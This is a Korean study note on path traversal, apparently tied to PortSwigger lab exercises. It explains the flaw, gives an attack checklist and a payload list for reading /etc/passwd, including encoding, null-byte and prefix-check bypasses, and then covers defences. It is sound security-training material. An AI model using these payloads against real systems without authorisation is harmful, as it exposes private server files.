# 경로 순회

- 원문 주제: Path traversal
- 공식 랩 목록: [LABS.md](../../LABS.md#path-traversal)

> 강의 내용을 옮기지 말고, 이해한 내용을 내 말로 정리하세요.
>
> 아래 내용은 직접 정리한 초안입니다. 랩을 풀면서 고치고 덧붙이세요.

## 핵심 개념

파일 경로에 `../` 같은 순회 문자열을 넣어, 의도된 디렉터리 밖의 파일(`/etc/passwd` 등)을 읽거나 쓰는 취약점(directory traversal). 애플리케이션이 사용자 입력을 파일 경로로 쓸 때 발생한다.

방어가 있으면 다음을 우회한다: 절대 경로, 중첩/인코딩된 순회 문자열, 널 바이트, 경로 접두사 검사.

## 공격 흐름 / 체크리스트

1. 파일명을 받는 파라미터를 찾는다(이미지 로드, 다운로드 등).
2. `../../../etc/passwd`를 넣어 본다.
3. 막히면 우회한다.
   - 순회 문자열 제거(비재귀) → `....//`
   - URL 디코딩 중복 → `%252e%252e%252f`
   - 시작 경로 검증 → 기대 접두사 뒤에 `../` 이어 붙이기
   - 확장자 검증 → 널 바이트 `%00`
4. 절대 경로가 통하면 바로 `/etc/passwd`.

## 자주 쓰는 페이로드

```text
../../../etc/passwd
/etc/passwd                       (절대 경로)
....//....//....//etc/passwd      (비재귀 제거 우회)
..%2f..%2f..%2fetc/passwd         (URL 인코딩)
..%252f..%252f..%252fetc/passwd   (이중 인코딩)
/var/www/images/../../../etc/passwd   (접두사 검증 우회)
../../../etc/passwd%00.png        (널 바이트로 확장자 우회)
```

## 방어 방법

- 사용자 입력을 파일 경로에 쓰지 않는 게 최선. 꼭 쓰면 **허용 목록**(아이디→파일 매핑)으로 간접 참조한다.
- 입력을 정규화(canonicalize)한 뒤, 기대 디렉터리 안에 있는지 확인한다.
- 파일 접근 권한을 최소화한다.

## 랩 풀이

풀이 노트는 이 폴더에 [템플릿](../_TEMPLATE.md)을 복사해서 만들고, 아래 '노트' 칸에 링크하세요.

| 상태 | 난이도 | 랩 | 노트 |
|:---:|---|---|---|
| ⬜ | 🟢 초급 | [파일 경로 순회: 단순한 경우](https://portswigger.net/web-security/file-path-traversal/lab-simple) |[풀이](01-simple.md) |
| ⬜ | 🟡 중급 | [파일 경로 순회: 순회 문자열이 차단될 때 절대 경로로 우회](https://portswigger.net/web-security/file-path-traversal/lab-absolute-path-bypass) |[풀이](02-absolute-path-bypass.md) |
| ⬜ | 🟡 중급 | [파일 경로 순회: 순회 문자열이 비재귀적으로 제거될 때](https://portswigger.net/web-security/file-path-traversal/lab-sequences-stripped-non-recursively) |[풀이](03-sequences-stripped-non-recursively.md) |
| ⬜ | 🟡 중급 | [파일 경로 순회: 불필요한 URL 디코딩으로 순회 문자열이 제거될 때](https://portswigger.net/web-security/file-path-traversal/lab-superfluous-url-decode) |[풀이](04-superfluous-url-decode.md) |
| ⬜ | 🟡 중급 | [파일 경로 순회: 경로 시작 부분을 검증할 때](https://portswigger.net/web-security/file-path-traversal/lab-validate-start-of-path) |[풀이](05-validate-start-of-path.md) |
| ⬜ | 🟡 중급 | [파일 경로 순회: 확장자 검증을 널 바이트로 우회](https://portswigger.net/web-security/file-path-traversal/lab-validate-file-extension-null-byte-bypass) |[풀이](06-validate-file-extension-null-byte-bypass.md) |

## 참고

- [PortSwigger — Path traversal](https://portswigger.net/web-security/file-path-traversal)
